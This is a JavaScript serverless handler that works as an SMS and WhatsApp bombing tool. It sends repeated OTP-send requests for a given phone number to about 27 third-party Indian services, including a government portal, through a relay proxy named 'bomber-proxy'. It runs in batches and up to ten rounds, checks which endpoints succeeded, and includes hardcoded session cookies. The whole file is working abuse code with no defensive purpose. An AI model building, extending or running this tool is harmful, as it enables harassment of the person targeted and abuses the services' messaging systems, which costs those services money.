const T = 8000;
const UA = "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36";
const UO = "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5";

const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
  "Access-Control-Allow-Headers": "Content-Type",
};

const BATCH_SIZE = 3;
const BATCH_DELAY_MS = 1;

const PROXY_BASE = "https://bomber-proxy.thestudyspark.workers.dev";

function targets(num) {
  const n = num.replace(/^(?:\+?91)/, "");
  const J = (o) => JSON.stringify(o);
  const F = { "Content-Type": "application/json" };
  const a = (name, type, url, method, headers, body) => ({ name, type, url, method, headers, body });

  return [ 
a("GoKwik SMS","SMS","https://gkx.gokwik.co/v3/gkstrict/auth/otp/send","POST",{"Content-Type":"application/json"},J({"phone":n,"country":"in"})),
a("NewMe SMS","SMS","https://prodapi.newme.asia/web/otp/request","POST",{"Content-Type":"application/json"},J({"mobile_number":n,"resend_otp_request":true})),
// === Additional Working APIs ===
a("Hungama OTP","SMS","https://communication.api.hungama.com/v1/communication/otp","POST",{"Content-Type":"application/json"},J({"mobileNo":n,"countryCode":"+91","appCode":"un","messageId":"1","device":"web"})),
a("Smytten","SMS","https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode","POST",{"Content-Type":"application/json"},J({"phone":n,"email":"test@example.com"})),
a("Housing.com","SMS","https://login.housing.com/api/v2/send-otp","POST",{"Content-Type":"application/json"},J({"phone":n,"country_url_name":"in"})),
    a("Api","SMS","https://api.pagarbook.com/auth/phone/otp/request?otpSize=6","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","deviceid":"28fc61a3-5680-44bd-92cd-2de2a380ac92"},J({"phone":n,"language":1})),
    a("Bonziapi","SMS","https://bonziapi.bonzicart.com/api/v1/buyer/auth/send-otp","POST",{"accept":"application/json, text/plain, */*","content-type":"application/json"},J({"phone":n,"purpose":"signup","fullName":"Vict Vugt"})),
    a("Heromotocorp","SMS","https://www.heromotocorp.com/content/hero-aem-website/in/en-in/my-account/good-life.externalLogin.json","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/x-www-form-urlencoded; charset=UTF-8","x-requested-with":"XMLHttpRequest","cookie":"affinity=\"854afb8a055bbc39\"; kndctr_154B7D2962E3DD940A495E75_AdobeOrg_identity=CiYwNTU4NTI0MzMyMDczOTc4NTA0ODYyMDY5MzA1MjAwNjIxNDQ0MVIRCLXC8JepNBgCKgRJTkQxMAGgAcfC8JepNLABAPABtcLwl6k0; kndctr_154B7D2962E3DD940A495E75_AdobeOrg_cluster=ind1; AMCV_154B7D2962E3DD940A495E75%40AdobeOrg=MCMID|05585243320739785048620693052006214441; JSESSIONID=node018nsv58ygdr1r1g8a7nsrtfc2f83.node0; s_vnc365=1829298331583%26vn%3D1; s_ivc=true; s_inv=0; s_ips=1029.6676025390625; s_tp=4685; __obref=bce78461-e8d4-4763-a13a-7e66b710cf9a; s_ppv=https%253A%252F%252Fwww.heromotocorp.com%252Fen-in%252Fmy-account%252Fgood-life.html%2C22%2C22%2C1029%2C2%2C15; s_nr30=1797762337056-New; s_tslv=1797762337062; _gcl_au=1.1.2090410916.1797762331.387527068.1797762344.1797762343","referer":"https://www.heromotocorp.com/en-in/my-account/good-life.html"},`mobileNumber=${n}`),
    a("Sujog","SMS","https://sujog.odisha.gov.in/user-otp/v1/_send?tenantId=od","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json;charset=UTF-8"},J({"RequestInfo":{"apiId":"Rainmaker","ver":".01","ts":"","action":"_send","did":"1","key":"","msgId":"20170310130900|en_IN","authToken":null},"otp":{"name":"Xehde","permanentCity":"od.cuttack","tenantId":"od","mobileNumber":n,"type":"register"}})),
    a("Api","SMS","https://api.pagarbook.com/auth/phone/otp/request?otpSize=6","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","deviceid":"28fc61a3-5680-44bd-92cd-2de2a380ac92"},J({"phone":n,"language":1})),
    a("Mystore","SMS","https://www.mystore.in/api/1/entity/ms.users/_/sendOtp?new_otp_flow=1","PUT",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","cookie":"admin_token=s%3AUuSDjqOpXlW9-td7LcMQ2WzEtJXUzyX5.CWnFt7ppApwQKQjWBUqVfKKCeUIjC8NNSbFWrKhsk3E","origin":"https://www.mystore.in","referer":"https://www.mystore.in/dashboard/","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"data":{"phone":`+91${n}`}})),
    a("Rs9-in","SMS","https://rs9-in.rs9uniors.com/services/user/auth/v1/sendCode","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"account":n,"deviceId":"7fa715d3f1e539ab3003071c1e5c089c","loginType":1,"phoneCountryCode":"+91","cfToken":""})),
    a("Marutisuzuki","SMS","https://www.marutisuzuki.com/app-service/api/v1/authenticate/send/otp","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json","origin":"https://www.marutisuzuki.com","referer":"https://www.marutisuzuki.com/subscribe/myaccount","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"mobile":n})),
    a("Hungama","SMS","https://chcommunication.api.hungama.com/v1/communication/otp","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","origin":"https://www.hungama.com","referer":"https://www.hungama.com/","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"mobileNo":n,"countryCode":"+91","appCode":"un","messageId":"1","emailId":"","subject":"Register","priority":"1","device":"web","variant":"v1","templateCode":1})),
    a("Visitapp","SMS","https://api.getvisitapp.com/v3/new-auth/login-phone","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"phone":n,"countryCode":91,"platform":"WEB","ssoInfo":null,"storedUTMParams":{"utmSource":"","utmCampaign":"Web LP - labs"},"emailCode":"","evId":""})),
    a("CreditSea","SMS","https://backend.creditsea.com/api/v1/otp/generate-otp","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","platform":"CREDITSEA"},J({"fName":null,"lName":null,"phoneNumber":n,"isWebUser":true})),
    a("IGP","SMS","https://www.igp.com/v2/loginSignup","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json; charset=UTF-8","x-requested-with":"XMLHttpRequest"},J({"email":"","mprefix":"91","mob":n,"cid":"99","claimNumber":false,"newUserFlag":false,"verifyOtp":false,"otp":"","isGuest":false,"isInternational":false})),
    a("Vidyakul","SMS","https://studypanda.live/api/vidyakul/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"send_otp","mobile":n})),
    a("Tarungrover","SMS","https://studypanda.live/api/tarungrover/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"send_otp","mode":"phone","mobile":n,"email":""})),
    a("Api","WhatsApp","https://api.pagarbook.com/auth/phone/otp/request?otpSize=6","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","deviceid":"28fc61a3-5680-44bd-92cd-2de2a380ac92"},J({"phone":n,"language":1,"channel":"WHATSAPP"})),
    a("SMS","SMS","https://studypanda.live/api/nt-auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json","device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g"},J({"action":"check_user","mobile":n,"device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g","is_sms":"1","app_id":"1772100600"})),
    a("WA","WhatsApp","https://studypanda.live/api/nt-auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json","device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g"},J({"action":"check_user","mobile":n,"device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g","is_sms":"2","app_id":"1772100600"})),
    a("SMS Old","SMS","https://studypanda.live/api/nt-auth","POST",F,J({action:"check_user",mobile:n,device_id:"jituxpanda_access_84b6e11126404350b2943e69d91b1427mx0c2pi0",is_sms:"1"})),
    a("WA Old","WhatsApp","https://studypanda.live/api/nt-auth","POST",F,J({action:"check_user",mobile:n,device_id:"jituxpanda_access_84b6e11126404350b2943e69d91b1427mx0c2pi0",is_sms:"2"})),
    a("SciFun","SMS",`https://studypanda.live/api/scienceandfun/login?phone=${n}`,"GET",{}),
    a("Vibrant","SMS",`https://studypanda.live/api/vibrant/login?phone=${n}`,"GET",{}),
    a("Rojgarwithankit","SMS","https://rojgarwithankit.co.in/api/app-session/otp-send","POST",{"accept":"application/json","accept-language":"en-US,en;q=0.9","content-type":"application/json","cookie":"base_url=https%3A%2F%2Frozgarapinew.teachx.in%2F; user_app_category=25; _dd_s_v2=aid=2bbb9928-4ccf-48dc-a73c-3a393535e432&id=ff101ad7-755b-4e9b-9a02-878c83b64c87&created=1798536254104&expire=1798537245289&c=0","origin":"https://rojgarwithankit.co.in","referer":"https://rojgarwithankit.co.in/","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36","x-device-id":"17c870f5-401d-4d3a-97b1-3ad4e83a70a8"},J({"phone":n,"purpose":"signup"}))
  ];
}

function splitUrl(fullUrl) {
  try {
    const u = new URL(fullUrl);
    return { base: `${u.protocol}//${u.host}`, endpoint: u.pathname + (u.search || "") };
  } catch {
    return { base: fullUrl, endpoint: "" };
  }
}

function analyzeResponse(status, txt, ct) {
  const body = (txt || "").trim();
  const low = body.toLowerCase();

  if (status < 200 || status >= 300) return { ok: false, reason: `HTTP ${status}` };
  if (!body) return { ok: false, reason: "Empty body (2xx)" };
  if ((ct || "").includes("text/html") && !/otp|success/i.test(low)) return { ok: false, reason: "HTML page (not API)" };
  if (/"success"\s*:\s*false/i.test(body) || /"status"\s*:\s*false/i.test(body) || /"ok"\s*:\s*false/i.test(body)) return { ok: false, reason: "Soft fail (success:false)" };
  if (/"(error|err|message)"\s*:\s*"/i.test(body) && /invalid|not valid|failed|error|denied|expired|missing|required/i.test(low)) return { ok: false, reason: "Soft fail (error message)" };
  if (/^(invalid|error|failed|unauthorized|forbidden)/i.test(body)) return { ok: false, reason: "Soft fail (" + body.slice(0, 40) + ")" };
  return { ok: true };
}

async function call(cfg) {
  const t0 = Date.now();
  const u = new URL(cfg.url);

  const headers = new Headers(cfg.headers || {});
  headers.set("x-target-host", u.host);

  const opts = {
    method: cfg.method || "GET",
    headers,
    signal: AbortSignal.timeout(T),
  };

  if (cfg.body !== undefined && cfg.method !== "GET" && cfg.method !== "HEAD") {
    opts.body = cfg.body;
  }

  const targetUrl = PROXY_BASE + u.pathname + u.search;

  const r = await fetch(targetUrl, opts);
  const ms = Date.now() - t0;
  const txt = await r.text();
  const ct = r.headers.get("content-type") || "";
  const verdict = analyzeResponse(r.status, txt, ct);

  if (!verdict.ok) {
    const e = new Error(verdict.reason);
    e.httpStatus = r.status;
    e.durationMs = ms;
    e.responseBody = txt.slice(0, 2000);
    throw e;
  }

  return { httpStatus: r.status, durationMs: ms, responseBody: txt.slice(0, 2000) };
}

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

export const onRequest = async ({ request }) => {
  if (request.method === "OPTIONS") return new Response(null, { status: 204, headers: CORS });

  const url = new URL(request.url);
  const raw = (url.searchParams.get("num") || url.searchParams.get("phone") || "").trim();
  if (!raw) return new Response("Missing ?num=<number>", { status: 400, headers: CORS });
  const num = raw.replace(/[\s()-]/g, "");
  if (!/^\+?\d{7,15}$/.test(num)) return new Response("Invalid phone number", { status: 400, headers: CORS });

  let delay = parseInt(url.searchParams.get("delay") || String(BATCH_DELAY_MS), 10);
  if (!Number.isFinite(delay) || delay < 0) delay = BATCH_DELAY_MS;
  if (delay > 5000) delay = 5000;

  let rounds = parseInt(url.searchParams.get("rounds") || "1", 10);
  if (!Number.isFinite(rounds) || rounds < 1) rounds = 1;
  if (rounds > 10) rounds = 10;

  const allApis = targets(num);
  const encoder = new TextEncoder();
  const t0 = Date.now();

  const stream = new ReadableStream({
    async start(controller) {
      const send = (obj) => controller.enqueue(encoder.encode(`data: ${JSON.stringify(obj)}\n\n`));

      send({ event: "start", total: allApis.length, delay, rounds });

      const succeeded = new Map();
      const failedFinal = [];
      let totalSent = 0;
      let totalFailed = 0;

      for (let round = 1; round <= rounds; round++) {
        send({ event: "round_start", round, total: rounds, attemptCount: allApis.length });
        const roundFailed = [];

        for (let i = 0; i < allApis.length; i += BATCH_SIZE) {
          const batch = allApis.slice(i, i + BATCH_SIZE);

          batch.forEach((cfg, j) => {
            send({ event: "request_start", round, index: i + j + 1, total: allApis.length, api: cfg.name });
          });

          const settled = await Promise.allSettled(batch.map(call));

          settled.forEach((o, j) => {
            const cfg = batch[j];
            const { base, endpoint } = splitUrl(cfg.url);

            if (o.status === "fulfilled") {
              totalSent++;
              const entry = {
                api: cfg.name, type: cfg.type, method: cfg.method,
                base, endpoint, url: cfg.url,
                httpStatus: o.value.httpStatus,
                durationMs: o.value.durationMs,
                response: o.value.responseBody,
                round,
              };
              const key = cfg.name + "|" + cfg.url;
              if (!succeeded.has(key)) succeeded.set(key, entry);
              send({ event: "result", status: "success", ...entry });
            } else {
              totalFailed++;
              const r = o.reason;
              const isT = r?.name === "TimeoutError" || r?.name === "AbortError";
              roundFailed.push(cfg);
              send({
                event: "result", status: "failed",
                api: cfg.name, type: cfg.type, method: cfg.method,
                base, endpoint, url: cfg.url,
                httpStatus: r?.httpStatus ?? null,
                error: isT ? `Timeout ${T}ms` : (r?.message || "Unknown"),
                response: r?.responseBody || "",
                round,
              });
            }
          });

          const isLastBatch = i + BATCH_SIZE >= allApis.length;
          const isLastRound = round === rounds;
          if (delay > 0 && !(isLastBatch && isLastRound)) {
            send({ event: "gap", ms: delay, round });
            await sleep(delay);
          }
        }

        send({ event: "round_done", round, remaining: roundFailed.length });

        if (round === rounds) {
          for (const cfg of roundFailed) {
            const { base, endpoint } = splitUrl(cfg.url);
            failedFinal.push({
              api: cfg.name, type: cfg.type, method: cfg.method,
              base, endpoint, url: cfg.url,
            });
          }
        }
      }

      send({
        event: "done",
        summary: {
          total: allApis.length * rounds,
          fulfilled: totalSent,
          rejected: totalFailed,
          rounds, delay,
          totalDurationMs: Date.now() - t0,
        },
        succeededApis: Array.from(succeeded.values()),
        failedApis: failedFinal,
      });

      controller.close();
    },
  });

  return new Response(stream, {
    headers: {
      "Content-Type": "text/event-stream",
      "Cache-Control": "no-cache",
      "Connection": "keep-alive",
      ...CORS,
    },
  });
};
